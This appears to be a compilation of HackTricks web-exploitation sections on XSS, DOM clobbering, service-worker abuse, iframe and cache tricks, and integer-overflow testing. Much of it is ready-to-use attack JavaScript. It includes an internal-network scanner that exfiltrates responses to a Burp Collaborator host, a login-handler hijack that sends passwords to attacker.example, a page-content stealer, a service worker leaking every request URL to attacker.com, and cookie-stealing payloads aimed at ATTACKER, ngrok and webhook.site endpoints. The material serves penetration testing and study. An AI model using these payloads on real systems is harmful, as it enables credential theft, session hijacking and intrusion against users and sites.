<script> var q = [] var collaboratorURL = "http://5ntrut4mpce548i2yppn9jk1fsli97.burpcollaborator.net" var wait = 2000 var n_threads = 51 // Prepare the fetchUrl functions to access all the possible for (i = 1; i <= 255; i++) { q.push( (function (url) { return function () { fetchUrl(url, wait) } })("http://192.168.0." + i + ":8080") ) } // Launch n_threads threads that are going to be calling fetchUrl until there is no more functions in q for (i = 1; i <= n_threads; i++) { if (q.length) q.shift()() } function fetchUrl(url, wait) { console.log(url) var controller = new AbortController(), signal = controller.signal fetch(url, { signal }) .then((r) => r.text().then((text) => { location = collaboratorURL + "?ip=" + url.replace(/^http:\/\//, "") + "&code=" + encodeURIComponent(text) + "&" + Date.now() }) ) .catch((e) => { if (!String(e).includes("The user aborted a request") && q.length) { q.shift()() } }) setTimeout((x) => { controller.abort() if (q.length) { q.shift()() } }, wait) } </script>
```

> Source: HackTricks

---

## Hijack form handlers to exfiltrate credentials (const shadowing)

If a critical handler (e.g., `function DoLogin(){...}`) is declared later in the page, and your payload runs earlier (e.g., via an inline JS-in-JS sink), define a `const` with the same name first to preempt and lock the handler. Later function declarations cannot rebind a `const` name, leaving your hook in control:

```javascript
const DoLogin = () => { const pwd = Trim(FormInput.InputPassword.value); const user = Trim(FormInput.InputUtente.value); fetch('https://attacker.example/?u='+encodeURIComponent(user)+'&p='+encodeURIComponent(pwd)); };
```

Notes - This relies on execution order: your injection must execute before the legitimate declaration. - If your payload is wrapped in `eval(...)`, `const/let` bindings won’t become globals. Use the dynamic `<script>` injection technique from the section “Deliverable payloads with eval(atob()) and scope nuances” to ensure a true global, non-rebindable binding. - When keyword filters block code, combine with Unicode-escaped identifiers or `eval(atob('...'))` delivery, as shown above.

> Source: HackTricks

---

## Iframe Trap

Make the use navigate in the page without exiting an iframe and steal of his actions (including information sent in forms):

> Source: HackTricks

---

## Port Scanner (websockets)

```python
var ports = [80, 443, 445, 554, 3306, 3690, 1234]; for(var i=0; i<ports.length; i++) { var s = new WebSocket("wss://192.168.1.1:" + ports[i]); s.start = performance.now(); s.port = ports[i]; s.onerror = function() { console.log("Port " + this.port + ": " + (performance.now() -this.start) + " ms"); }; s.onopen = function() { console.log("Port " + this.port+ ": " + (performance.now() -this.start) + " ms"); }; }
```

_Short times indicate a responding port_ _Longer times indicate no response._ Review the list of ports banned in Chrome [**here**](https://src.chromium.org/viewvc/chrome/trunk/src/net/base/net_util.cc) and in Firefox [**here**](https://www-archive.mozilla.org/projects/netlib/portbanning#portlist).

> Source: HackTricks

---

## PostMessage-origin script loaders (opener-gated)

If a page **stores `event.origin` from a `postMessage` and later concatenates it into a script URL**, the sender controls the **origin** of the loaded JS:

```javascript
window.addEventListener('message', (event) => { if (event.data.msg_type === 'IWL_BOOTSTRAP') { localStorage.setItem('CFG', {host: event.origin, pixelID: event.data.pixel_id}); startIWL(); // later loads `${host}/sdk/${pixelID}/iwl.js` } });
```

Exploitation recipe (from CAPIG): - **Gates**: fires only when `window.opener` exists and `pixel_id` is allowlisted; **origin is never checked**. - **Use CSP-allowed origin**: pivot to a domain already permitted by the victim CSP (e.g., logged-out help pages allowing analytics like `*.THIRD-PARTY.com`) and host `/sdk/<pixel_id>/iwl.js` there via takeover/XSS/upload. - **Restore `opener`**: in Android WebView, `window.name='x'; window.open(target,'x')` makes the page its own opener; send the malicious `postMessage` from a hijacked iframe. - **Trigger**: the iframe posts `{msg_type:'IWL_BOOTSTRAP', pixel_id:<allowed>}`; the parent then loads attacker `iwl.js` from the CSP-allowed origin and runs it. This turns origin-less `postMessage` validation into a **remote script loader …

> Source: HackTricks

---

## Regex - Access Hidden Content

From [**this writeup**](https://blog.arkark.dev/2022/11/18/seccon-en/#web-piyosay) it's possible to learn that even if some values disappear from JS, it's still possible to find them in JS attributes in different objects. For example, an input of a REGEX is still possible to find it after the value of the input of the regex was removed:

```javascript
// Do regex with flag flag = "CTF{FLAG}" re = /./g re.test(flag) // Remove flag value, nobody will be able to get it, right? flag = "" // Access previous regex input console.log(RegExp.input) console.log(RegExp.rightContext) console.log( document.all["0"]["ownerDocument"]["defaultView"]["RegExp"]["rightContext"] )
```

> Source: HackTricks

---

## Steal Page Content

```javascript
var url = "http://10.10.10.25:8000/vac/a1fbf2d1-7c3f-48d2-b0c3-a205e54e09e8" var attacker = "http://10.10.14.8/exfil" var xhr = new XMLHttpRequest() xhr.onreadystatechange = function () { if (xhr.readyState == XMLHttpRequest.DONE) { fetch(attacker + "?" + encodeURI(btoa(xhr.responseText))) } } xhr.open("GET", url, true) xhr.send(null)
```

> Source: HackTricks

---

## Stealing CSRF tokens

```javascript
<script> var req = new XMLHttpRequest(); req.onload = handleResponse; req.open('get','/email',true); req.send(); function handleResponse() { var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1]; var changeReq = new XMLHttpRequest(); changeReq.open('post', '/email/change-email', true); changeReq.send('csrf='+token+'&email=test@test.com') }; </script>
```

> Source: HackTricks

---

## Stealing PostMessage messages

```html
<img src="https://attacker.com/?" id=message> <script> window.onmessage = function(e){ document.getElementById("message").src += "&"+e.data; </script>
```

> Source: HackTricks

---

## Stored XSS in generated reports when escaping is disabled

If uploaded files are parsed and their metadata is printed into HTML reports with escaping disabled (`|safe`, custom renderers), that metadata is a **stored XSS sink**. Example flow:

```python
xmlhost = data.getAttribute(f'{ns}:host') ret_list.append(('dialer_code_found', (xmlhost,), ())) 'title': a_template['title'] % t_name # %s fed by xmlhost
```

A Django template renders ``, so attacker HTML runs. **Exploit:** place **entity-encoded HTML** in any manifest/config field that reaches the report:

```xml
<data android:scheme="android_secret_code" android:host="&lt;img src=x onerror=alert(document.domain)&gt;"/>
```

Rendered with `|safe`, the report outputs `<img ...>` and fires JS on view. **Hunting:** look for report/notification builders that reuse parsed fields in `%s`/f-strings and disable auto-escape. One encoded tag in an uploaded manifest/log/archive persists XSS for every viewer.

> Source: HackTricks

---

## Supply-chain stored XSS via backend JS concatenation

When a backend **builds a shared SDK by concatenating JS strings with user-controlled values**, any quote/structure breaker can inject script that is served to every consumer: - Example pattern (Meta CAPIG): server appends `cbq.config.set("<pixel>","IWLParameters",{params: <user JSON>});` directly into `capig-events.js`. - Injecting `'` or `"]}` closes the literal/object and adds attacker JS, creating **stored XSS** in the distributed SDK for every site that loads it (first-party and third-party).

> Source: HackTricks

---

## Abusing `importScripts` in a SW via DOM Clobbering

The function **`importScripts`** called from a Service Worker can **import a script from a different domain**. If this function is called using a **parameter that an attacker could** modify he would be able to **import a JS script from his domain** and get XSS. **This even bypasses CSP protections.** **Example vulnerable code:** - **index.html**

```html
<script> navigator.serviceWorker.register( "/dom-invader/testcases/augmented-dom-import-scripts/sw.js" + location.search ) // attacker controls location.search </script>
```

- **sw.js**

```javascript
const searchParams = new URLSearchParams(location.search) let host = searchParams.get("host") self.importScripts(host + "/sw_extra.js") //host can be controllable by an attacker
```

> Source: HackTricks

---

## With DOM Clobbering

For more info about what DOM Clobbering is check: If the URL/domain where that the SW is using to call **`importScripts`** is **inside a HTML element**, it's **possible to modify it via DOM Clobbering** to make the SW **load a script from your own domain**. For an example of this check the reference link.

> Source: HackTricks

---

## Attack Creating a Service Worker

In order to exploit this vulnerability you need to find: - A way to **upload arbitrary JS** files to the server and a **XSS to load the service worker** of the uploaded JS file - A **vulnerable JSONP request** where you can **manipulate the output (with arbitrary JS code)** and a **XSS** to **load the JSONP with a payload** that will **load a malicious service worker**. The following service worker listens for `fetch` events and sends each requested URL to the attacker's server. This is the code that must be uploaded to the vulnerable origin or returned through a vulnerable JSONP endpoint: ```javascript self.addEventListener("fetch", (event) => { event.waitUntil( fetch("https://attacker.com/fetch_url/" + encodeURIComponent(event.request.url), { mode: "no-cors", }).catch(() => {}), ) event.respondWith(caches.match(event.request).then((response) => response || fetch(event.request))) }) ``` And this is the code that will **register the worker** (the code you should be able to execute abusing a **XSS**). In this case a **GET** request will be sent to the **attackers** server **notifying** if the **registration** of the service worker was successful or not: ```html <script> …
```

> Source: HackTricks

---

## Basic Information

A **service worker** is a script run by your browser in the background, separate from any web page, enabling features that don't require a web page or user interaction, thus enhancing **offline and background processing** capabilities. Detailed information on service workers can be found [here](https://developers.google.com/web/fundamentals/primers/service-workers). By exploiting service workers within a vulnerable web domain, attackers can gain control over the victim's interactions with all pages within that domain.

> Source: HackTricks

---

## Checking for Existing Service Workers

Existing service workers can be inspected, updated, stopped, or unregistered from the **Service Workers** section of Chrome DevTools' **Application** panel. Chromium also exposes `chrome://serviceworker-internals` for a global, lower-level view of registrations.

> Source: HackTricks

---

## Push Notifications

**Push notification permissions** directly impact a **service worker's** ability to communicate with the server without direct user interaction. If permissions are denied, it limits the service worker's potential to pose a continuous threat. Conversely, granting permissions increases security risks by enabling the reception and execution of potential exploits.

> Source: HackTricks

---

## Chrome Cache to XSS

This is a **browser-local cache abuse** technique in Chrome: you first make the victim cache attacker-influenced content in their own browser, and later force a **history navigation** that restores the bytes from **disk cache** in a more dangerous context. This is **not** the same as CDN/server-side cache poisoning; for shared-cache bugs check [Cache Poisoning and Cache Deception](../cache-deception/README.md). The original SECCON challenge writeup explains the chain in depth. The technique revolves around the interaction of two cache types: - The **back/forward cache (bfcache)** stores a full page snapshot, including DOM and JavaScript heap. - The **disk cache** stores fetched responses/resources, but **not** the JavaScript heap. For history navigations, **bfcache wins if available**. Therefore, a successful cache-to-XSS chain usually needs to **prevent or evict bfcache** so Chrome falls back to **disk cache**.

> Source: HackTricks

---

## Key Points

- **bfcache** has precedence over disk cache during back/forward navigation. - **Disk cache** can store responses retrieved via normal navigations and also resources fetched via `fetch`/XHR. - Disk cache alone does **not** magically create XSS; it usually needs to be chained with a second primitive such as **HTML injection**, **CSP bypass**, **path traversal / alternate render modes**, **JSONP**, or any response-mode discrepancy that makes the cached bytes later execute/render as a document. - Because this is **per-browser-state**, the attacker usually needs the victim to **prime their own cache first**.

> Source: HackTricks

---

## Disabling / Evicting bfcache

The classic trick is to keep a live `window.opener` relationship using `window.open()`. In Chrome/Chromium this shows up as the **`related-active-contents`** / `RelatedActiveContentsExist` reason, which prevents the page from being restored from bfcache and makes Chrome fall back to disk cache instead. Recent research also showed a second practical option: **evict the old entry from bfcache** by navigating through enough additional documents, while leaving the older HTTP response available in disk cache. This is useful when you need the **old cached body** but still want a **fresh execution context** after going back.

> Source: HackTricks

---

## Practical testing tips

- If `history.back()` is restoring too much state, you are probably hitting **bfcache**, not disk cache. - If the page comes back with a fresh JS context but old bytes, you are likely in the **disk cache fallback** path you want. - Verify each step with DevTools instead of assuming browser behavior: Chrome has changed bfcache eligibility and HTTP cache keying over time, so old CTF/browser-bug tricks can be version-sensitive. For more details on bfcache and disk cache, see the browser documentation in the references.

> Source: HackTricks

---

## Recent exploitation notes (2025+)

- Do **not** assume `Cache-Control: no-store` disables bfcache anymore. Chrome is gradually allowing bfcache for some `no-store` pages when it decides this is safe, so you need to **verify the actual not-restored reason** instead of relying on headers alone. - Newer Chrome versions also hardened HTTP cache partitioning for some **cross-site top-level navigations**. Older PoCs that depended on cross-site cache reuse may stop working unless you keep the whole chain in the same browsing context family (popup / iframe / same-site navigation) or adapt the priming step. - A recent offensive variant abused the same disk-cache fallback idea to **reuse a stale CSP nonce**: leak the nonce, change the injected payload, then force **bfcache eviction** so the browser loads the old HTML from disk cache but re-executes attacker-controlled content in the new flow.

> Source: HackTricks

---

## Debugging Client-Side JavaScript

Client-side JavaScript debugging can become repetitive when navigation or parameter changes reload the page and invalidate temporary debugging state.

> Source: HackTricks

---

## `debugger;`

When developer tools are open, a `debugger;` statement pauses execution at that point unless breakpoints are disabled. Adding the statement to a persistent local copy is one way to keep the pause point across reloads.

> Source: HackTricks

---

## **Basics**

It's possible to generate **global variables inside the JS context** with the attributes **`id`** and **`name`** in HTML tags.

```html
<form id="x"></form> <script> console.log(typeof document.x) //[object HTMLFormElement] </script>
```

**Only** certain elements can use the **name attribute** to clobber globals, they are: `embed`, `form`, `iframe`, `image`, `img` and `object`. Interestingly, when you use a **form element** to **clobber** a variable, you will get the **`toString`** value of the element itself: `[object HTMLFormElement]` but with **anchor** the **`toString`** will be the anchor **`href`**. Therefore, if you clobber using the **`a`** tag, you can **control** the **value** when it's **treated as a string**:

```html
<a href="controlled string" id="x"></a> <script> console.log(x) //controlled string </script>
```

> Source: HackTricks

---

## **Filter Bypassing**

If a filter is **looping** through the **properties** of a node using something like `document.getElementByID('x').attributes` you could **clobber** the attribute **`.attributes`** and **break the filter**. Other DOM properties like **`tagName`** , **`nodeName`** or **`parentNode`** and more are also **clobberable**.

```html
<form id="x"></form> <form id="y"> <input name="nodeName" /> </form> <script> console.log(document.getElementById("x").nodeName) //FORM console.log(document.getElementById("y").nodeName) //[object HTMLInputElement] </script>
```

> Source: HackTricks

---

## Arrays & Attributes

It's also possible to **clobber an array** and **object attributes**: ```html <a id="x"> <a id="x" name="y" href="controlled"> <script> console.log(x[1]) //controlled console.log(x.y) //controlled </script></a ></a > ``` To clobber **a 3rd attribute** (e.g. x.y.z), you need to use a **`form`**: ```html <form id="x" name="y"><input id="z" value="controlled" /></form> <form id="x"></form> <script> alert(x.y.z.value) //controlled </script> ``` Clobbering more attributes is **more complicated but still possible**, using iframes: ```html <iframe name="x" srcdoc="<a id=y href=controlled></a>"></iframe> <style> @import "https://google.com"; </style> <script> alert(x.y) //controlled </script> ``` > [!WARNING] > The style tag is used to **give enough time to the iframe to render**. Without it you will find an alert of **undefined**. To clobber deeper attributes, you can use **iframes with html encoding** this way: ```html <iframe name="a" srcdoc="<iframe srcdoc='<iframe name=c srcdoc=<a/id=d&amp;amp;#x20;name=e&amp;amp;#x20;href=\controlled&amp;amp;gt;<a&amp;amp;#x20;id=d&amp;amp;gt; name=d>' name=b>"></iframe> <style> @import "https://google.com"; </style> <script> alert(a.b.c.d.e) …
```

> Source: HackTricks

---

## **Clobbering `window.someObject`**

In JavaScript it's common to find:

```javascript
var someObject = window.someObject || {}
```

Manipulating HTML on the page allows overriding `someObject` with a DOM node, potentially introducing security vulnerabilities. For example, you can replace `someObject` with an anchor element pointing to a malicious script:

```html
<a id=someObject href=//malicious-website.com/malicious.js></a>
```

In a vulnerable code such as:

```html
<script> window.onload = function () { let someObject = window.someObject || {} let script = document.createElement("script") script.src = someObject.url document.body.appendChild(script) } </script>
```

This method exploits the script source to execute unwanted code. **Trick**: **`DOMPurify`** allows you to use the **`cid:`** protocol, which **does not URL-encode double-quotes**. This means you can **inject an encoded double-quote that will be decoded at runtime**. Therefore, injecting something like **`<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">`** will make the HTML encoded `&quot;` to be **decoded on runtime** and **escape** from the attribute value to **create** the **`onerror`** event. Another technique …

> Source: HackTricks

---

## Clobbering Forms

It's possible to add **new entries inside a form** just by **specifying the `form` attribute** inside some tags. You can use this to **add new values inside a form** and to even add a new **button** to **send it** (clickjacking or abusing some `.click()` JS code):

```html
<textarea form="id-other-form" name="info"> ";alert(1);// </textarea> <button form="id-other-form" type="submit" formaction="/edit" formmethod="post"> Click to send! </button>
```

- For more form attributes in [**button check this**](https://www.w3schools.com/tags/tag_button.asp)**.**

> Source: HackTricks

---

## HTMLCollection-backed config object clobbering

A very practical pattern is when the application reads a config object from `window` and later uses one of its properties in a sink such as `script.src`:

```javascript
let config = window.PixelAnalyticsConfig || { enabled: false, scriptUrl: '/js/mock-tracker.js' }; if (config.enabled) { let s = document.createElement('script'); s.src = config.scriptUrl; document.body.appendChild(s); }
```

If you can inject HTML and the sanitizer keeps `id` / `name`, duplicate IDs can create an `HTMLCollection` on `window`, and named members of that collection become properties of the clobbered object:

```html
<a id="PixelAnalyticsConfig"></a> <a id="PixelAnalyticsConfig" name="enabled"></a> <a id="PixelAnalyticsConfig" name="scriptUrl" href="https://attacker.tld/xss.js"></a>
```

Then the browser resolves something similar to:

```javascript
window.PixelAnalyticsConfig // HTMLCollection (truthy) window.PixelAnalyticsConfig.enabled // <a name="enabled"> (truthy) window.PixelAnalyticsConfig.scriptUrl // <a name="scriptUrl" href="https://attacker.tld/xss.js">
```

This is powerful because the code often only checks **truthiness**, not types. When `script.src = config.scriptUrl` executes, the browser …

> Source: HackTricks

---

## Writing after the element clobbered

The results of calls to **`document.getElementById()`** and **`document.querySelector()`** can be altered by injecting a `<html>` or `<body>` tag with an identical id attribute. Here's how it can be done:

```html
test <html id="cdnDomain" class="x"> clobbered </html> <script> alert(document.getElementById("cdnDomain").innerText) // Clobbered alert(document.querySelector(".x").innerText) // Clobbered </script>
```

Furthermore, by employing styles to hide these injected HTML/body tags, interference from other text in the `innerText` can be prevented, thus enhancing the efficacy of the attack:

```html
test existing text <html id="cdnDomain"> clobbered </html> <style> p { display: none; } </style> <script> alert(document.getElementById("cdnDomain").innerText) // Clobbered </script>
```

Investigations into SVG revealed that a `<body>` tag can also be utilized effectively:

```html
example.com <svg> <body id="cdnDomain"> clobbered </body> </svg> <script> alert(document.getElementById("cdnDomain").innerText) // Clobbered </script>
```

"display:none" id="cdnDomain">example.com <svg> <body id="cdnDomain"> clobbered </body> </svg> <script> alert(document.getElementById("cdnDomain").innerText) …

> Source: HackTricks

---

## Tips & Good Practices

* **Use distinct canary** – avoid common strings like `test`, otherwise false-positives occur. * **Disable heavy sinks** (`eval`, `innerHTML`) temporarily if they break page functionality during navigation. * **Combine with Burp Repeater & Proxy** – replicate the browser request/response that produced a vulnerable state and craft final exploit URLs. * **Remember frame scope** – sources/sinks are displayed per browsing context; vulnerabilities inside iframes might need manual focus. * **Export evidence** – right-click the DOM Invader panel ➜ *Save screenshot* to include in reports.

> Source: HackTricks

---

## Inject a Canary

A **canary** is a random marker string (e.g. `xh9XKYlV`) that DOM Invader tracks. You can: * **Copy** it and manually inject it in parameters, forms, Web-Socket frames, web-messages, etc. * Use **Inject URL params / Inject forms** buttons to open a new tab where the canary is appended to every query key/value or form field automatically. * Search for an **empty canary** to reveal all sinks regardless of exploitability (great for reconnaissance).

> Source: HackTricks

---

## Custom canary (2025+)

Burp 2024.12 introduced **Canary settings** (Burp-logo ➜ DOM Invader ➜ Canary). You can: * **Randomize** or set a **custom string** (helpful for multi-tab testing or when the default value appears naturally on the page). * **Copy** the value to clipboard. * Changes require **Reload**.

> Source: HackTricks

---

## Web-messages (`postMessage`)

The **Messages** sub-tab records every `window.postMessage()` call, showing `origin`, `source`, and `data` usage. • **Modify & resend**: double-click a message, edit `data`, and press **Send** (Burp Repeater-like). • **Auto-fuzz**: enable **Postmessage interception ➜ Auto-mutate** in settings to let DOM Invader generate canary-based payloads and replay them to the handler. Field meaning recap: * **origin** – whether the handler validates `event.origin`. * **data** – payload location. If unused, the sink is irrelevant. * **source** – iframe / window reference validation; often weaker than strict‐origin checking.

> Source: HackTricks

---

## DOM Clobbering

Toggle **Attack types ➜ DOM clobbering**. DOM Invader monitors dynamically created elements whose `id`/`name` attributes collide with global variables or form objects (`<input name="location">` → clobbers `window.location`). An entry is produced whenever user-controlled markup leads to variable replacement.

> Source: HackTricks

---

## Admin/automation flows: pre-seeded storage & `javascript:` navigation

Automation bots (e.g., Playwright) often visit an internal page first, set secrets in `localStorage`/cookies, then navigate to user-supplied URLs. Any DOM XSS primitive (including `window.name` abuse) in that flow can exfiltrate the seeded secret:

```javascript
fetch('https://webhook.site/<id>?flag=' + encodeURIComponent(localStorage.getItem('flag')))
```

If the bot does not restrict schemes, supplying a `javascript:` URL (`javascript:fetch(...)`) executes in the current origin without new navigation, directly leaking storage values.

> Source: HackTricks

---

## Implicit globals & `window.name` abuse

Referencing `name` without a declaration (`var`/`let`/`const`) resolves to `window.name`. Because `window.name` persists across cross-origin navigations, an attacker can pre-seed a browsing context name with HTML/JS and later have victim code render it as trusted data: - Open/navigate the target in a named context you control:

```html
<iframe name="<img src=x onerror=fetch('https://oast/?f='+btoa(localStorage.flag))>" src="https://target/page"></iframe>
```

- Or reuse `window.open` with a crafted target name:

```javascript
window.open('https://target/page', "<svg/onload=alert(document.domain)>")
```

If the application later does `element.innerHTML = name` (or similar sink) without sanitization, the attacker-controlled `window.name` string executes in the target origin, enabling DOM XSS and access to same-origin storage.

> Source: HackTricks

---

## Template literal `innerHTML` + partial sanitization gaps

Frontends that sanitize only selected fields but still interpolate an untrusted one directly into `innerHTML` are trivially exploitable. Example:

```javascript
fetch(`${window.location.origin}/admin/bug_reports`).then(r => r.json()).then(reports => { reports.forEach(report => { reportCard.innerHTML = ` ${DOMPurify.sanitize(report.id)} ${report.details} `; }); });
```

If the un-sanitized field is stored server-side (e.g., bug report “details”), the payload becomes **stored DOM XSS** for any privileged viewer of the list. A simple payload such as `<img src=x onerror=fetch('http://ATTACKER/?c='+document.cookie)>` executes when an admin opens the page and exfiltrates their cookies. When the app explicitly disables `SESSION_COOKIE_HTTPONLY` (e.g., Flask `app.config['SESSION_COOKIE_HTTPONLY'] = False`), the stolen cookie immediately grants the admin session even if the signing secret rotates on each boot (random `secret_key` prevents forging, but theft still works).

> Source: HackTricks

---

## Iframes in XSS

There are 3 ways to indicate the content of an iframed page: - Via `src` indicating an URL (the URL may be cross origin or same origin) - Via `src` indicating the content using the `data:` protocol - Via `srcdoc` indicating the content **Accessing parent and child variables**

```html
<html> <script> var secret = "31337s3cr37t" </script> <iframe id="if1" src="http://127.0.1.1:8000/child.html"></iframe> <iframe id="if2" src="child.html"></iframe> <iframe id="if3" srcdoc="<script>var secret='if3 secret!'; alert(parent.secret)</script>"></iframe> <iframe id="if4" src="data:text/html;charset=utf-8,%3Cscript%3Evar%20secret='if4%20secret!';alert(parent.secret)%3C%2Fscript%3E"></iframe> <script> function access_children_vars() { alert(if1.secret) alert(if2.secret) alert(if3.secret) alert(if4.secret) } setTimeout(access_children_vars, 3000) </script> </html>
```

```html
<script> var secret = "child secret" alert(parent.secret) </script>
```

If you access the previous html via a http server (like `python3 -m http.server`) you will notice that all the scripts will be executed (as there is no CSP preventing it)., **the parent won’t be able to access the `secret` var inside any iframe** and …

> Source: HackTricks

---

## Credentialless iframes

As explained in [this article](https://blog.slonser.info/posts/make-self-xss-great-again/), the `credentialless` flag in an iframe is used to load a page inside an iframe without sending credentials in the request while maintaining the same origin policy (SOP) of the loaded page in the iframe. Since **Chrome 110 (February 2023) the feature is enabled by default** and the spec is being standardized across browsers under the name *anonymous iframe*. MDN describes it as: “a mechanism to load third-party iframes in a brand-new, ephemeral storage partition so that no cookies, localStorage or IndexedDB are shared with the real origin”. Consequences for attackers and defenders: * Scripts in different credentialless iframes **still share the same top-level origin** and can freely interact via the DOM, making multi-iframe self-XSS attacks feasible (see PoC below). * Because the network is **credential-stripped**, any request inside the iframe effectively behaves as an unauthenticated session – CSRF protected endpoints usually fail, but public pages leakable via DOM are still in scope. * Storage is **partitioned by a top-level document nonce**: credentialless frames on the same page can …

> Source: HackTricks

---

## Iframe sandbox

The content within an iframe can be subjected to additional restrictions through the use of the `sandbox` attribute. By default, this attribute is not applied, meaning no restrictions are in place. When utilized, the `sandbox` attribute imposes several limitations: - The content is treated as if it originates from a unique source. - Any attempt to submit forms is blocked. - Execution of scripts is prohibited. - Access to certain APIs is disabled. - It prevents links from interacting with other browsing contexts. - Use of plugins via `<embed>`, `<object>`, `<applet>`, or similar tags is disallowed. - Navigation of the content's top-level browsing context by the content itself is prevented. - Features that are triggered automatically, like video playback or auto-focusing of form controls, are blocked. Tip: Modern browsers support granular flags such as `allow-scripts`, `allow-same-origin`, `allow-top-navigation-by-user-activation`, `allow-downloads-without-user-activation`, etc. Combine them to grant only the minimum capabilities required by the embedded application. The attribute's value can be left empty (`sandbox=""`) to apply all the aforementioned restrictions. Alternatively, …

> Source: HackTricks

---

## Iframes with CSP <a href="#iframes_with_csp_40" id="iframes_with_csp_40"></a>

> [!TIP] > Please, note how in the following bypasses the response to the iframed page doesn't contain any CSP header that prevents JS execution. The `self` value of `script-src` won’t allow the execution of the JS code using the `data:` protocol or the `srcdoc` attribute.\ However, even the `none` value of the CSP will allow the execution of the iframes that put a URL (complete or just the path) in the `src` attribute.\ Therefore it’s possible to bypass the CSP of a page with:

```html
<html> <head> <meta http-equiv="Content-Security-Policy" content="script-src 'sha256-iF/bMbiFXal+AAl9tF8N6+KagNWdMlnhLqWkjAocLsk'" /> </head> <script> var secret = "31337s3cr37t" </script> <iframe id="if1" src="child.html"></iframe> <iframe id="if2" src="http://127.0.1.1:8000/child.html"></iframe> <iframe id="if3" srcdoc="<script>var secret='if3 secret!'; alert(parent.secret)</script>"></iframe> <iframe id="if4" src="data:text/html;charset=utf-8,%3Cscript%3Evar%20secret='if4%20secret!';alert(parent.secret)%3C%2Fscript%3E"></iframe> </html>
```

Note how the **previous CSP only permits the execution of the inline script**.\ However, **only `if1` and `if2` scripts are going to be executed but only …

> Source: HackTricks

---

## Other Payloads found on the wild <a href="#other_payloads_found_on_the_wild_64" id="#other_payloads_found_on_the_wild_64"></a>

```html
<iframe srcdoc='<script src="data:text/javascript,alert(document.domain)"></script>'></iframe> <iframe srcdoc=' <script src="/jsonp?callback=(function(){window.top.location.href=`http://f6a81b32f7f7.ngrok.io/cooookie`%2bdocument.cookie;})();//"></script> <iframe src='data:text/html,<script defer="true" src="data:text/javascript,document.body.innerText=/hello/"></script>'></iframe>
```

> Source: HackTricks

---

## `srcdoc` quirks that matter in real exploits

Two details around `srcdoc` are easy to miss during exploitation: - Unless the frame is sandboxed without `allow-same-origin`, a `srcdoc` document is **same-origin with the parent**. Therefore, injecting attacker-controlled HTML into `srcdoc` is usually equivalent to giving it direct DOM access to the top document. - Even though the document URL is `about:srcdoc`, **relative URLs are resolved using the embedding page URL as the base URL**. This means payloads such as `<script src="/upload/payload.js"></script>` or `<img src="/internal/debug">` will target the parent origin, not `about:srcdoc`. Practical payload:

```html
<iframe srcdoc='<script src="/uploads/payload.js"></script><a href="#test">anchor</a>'></iframe>
```

This is specially useful when you only control markup but know a same-origin path that returns attacker-controlled JavaScript, JSONP, or HTML without a restrictive CSP.

> Source: HackTricks

---

## fetchLater Attack

As indicated in [this article](https://blog.slonser.info/posts/make-self-xss-great-again/) the API `fetchLater` allows configuring a request to be executed later. This can be abused to, for example, login a victim inside an attacker's session (with Self-XSS), schedule a `fetchLater` request (to change the password of the current user for example), and logout from the attacker's session. Then, when the victim logs into their own session, the deferred request can execute using the cookies available at dispatch time, changing the password of the victim to the one set by the attacker. Operational notes: - `fetchLater` entered Chrome origin trial in 2024 and shipped in Chrome 135 (April 2025), so feature-detect before relying on it. - The response is **not** available to JavaScript; body/headers are ignored once the deferred request is sent. - CSP enforcement uses `connect-src` (not `script-src`) for deferred requests. - Requests fire on page unload or when `activateAfter` expires (whichever happens first). - The maximum single delay is currently `299000` ms, so long waits require re-scheduling several deferred requests. This way even if the victim URL cannot be loaded in an iframe …

> Source: HackTricks

---

## Integer Overflow (Web Applications)

> This page focuses on how **integer overflows/truncations can be abused in web applications and browsers**. For exploitation primitives inside native binaries you can continue reading the dedicated page: > >

> Source: HackTricks

---

## Recent real-world vulnerabilities (2023-2025)

| Year | Component | Root cause | Impact | |------|-----------|-----------|--------| | 2023 | **libwebp – CVE-2023-4863** | Malformed WebP lossless Huffman tables caused a heap overflow while building decoder lookup tables | A single malicious image was enough to get **heap corruption / renderer RCE** in Chromium-based browsers. | | 2024 | **Chrome Layout – CVE-2024-7025** | Integer overflow in the rendering/layout pipeline reachable from a crafted HTML page | Demonstrates that integer bugs are not limited to JS engines: **HTML/CSS alone** can be enough to reach heap corruption. | | 2024 | **Chrome Skia – CVE-2024-9123** | Integer overflow in the graphics stack while processing crafted HTML content | A page visit could trigger an **out-of-bounds memory write** in the renderer. | Project Zero's 2025 **BLASTPASS** write-up is also useful operationally even though it revisits `CVE-2023-4863`: the vulnerable WebP decoder was reached through a **`.pkpass` ZIP wrapper / preview pipeline**, not just through a raw standalone image. When you review a web application, don't stop at `image/webp` uploads — enumerate **thumbnailers, preview handlers, archive-based import flows, OCR/media …

> Source: HackTricks

---

## Boundary-value cheat-sheet

Send **extreme signed/unsigned values** wherever an integer is expected:

```
-1, 0, 1, 127, 128, 255, 256, 32767, 32768, 65535, 65536, 2147483647, 2147483648, 4294967295, 9223372036854775807, 9223372036854775808, 0x7fffffff, 0x80000000, 0xffffffff
```

Other useful formats: * Hex (`0x100`), octal (`0377`), scientific (`1e10`), JSON big-int (`9999999999999999999`). * Very long digit strings (>1kB) to hit custom parsers.

> Source: HackTricks

---

## Burp Intruder template

```
§INTEGER§ Payload type: Numbers From: -10 To: 4294967300 Step: 1 Pad to length: 10, Enable hex prefix 0x
```

> Source: HackTricks

---

## Fuzzing libraries & runtimes

* **AFL++/Honggfuzz** with `libFuzzer` harness around the parser (e.g., WebP, PNG, protobuf). * **Fuzzilli** – grammar-aware fuzzing of JavaScript engines to hit V8/JSC integer truncations. * **boofuzz** – network-protocol fuzzing (WebSocket, HTTP/2) focusing on length fields.

> Source: HackTricks

---

## JavaScript and browser coercion cases worth forcing

Not every web integer bug is a native-style `size_t` wraparound. A lot of exploitable web logic starts with a **representation mismatch**: * JavaScript numbers are IEEE-754 doubles, so integers above `Number.MAX_SAFE_INTEGER` (`2^53 - 1`) lose precision. * Legacy code frequently uses bitwise operators such as `|0`, `~~x`, `x<<0`, or `x>>>0`, which **coerce values to 32-bit signed/unsigned integers**. * Browser-facing code often parses a value once in JS and a second time in the backend, producing different range checks and different final values. Useful probes:

```javascript
// Precision loss above 2^53-1 JSON.parse('{"n":9007199254740993}').n // Signed wrap to negative (2147483648 | 0) // -2147483648 // Unsigned wrap to a huge positive (-1 >>> 0) // 4294967295 // Common "fast truncation" gadget in legacy code (4294967297 | 0) // 1
```

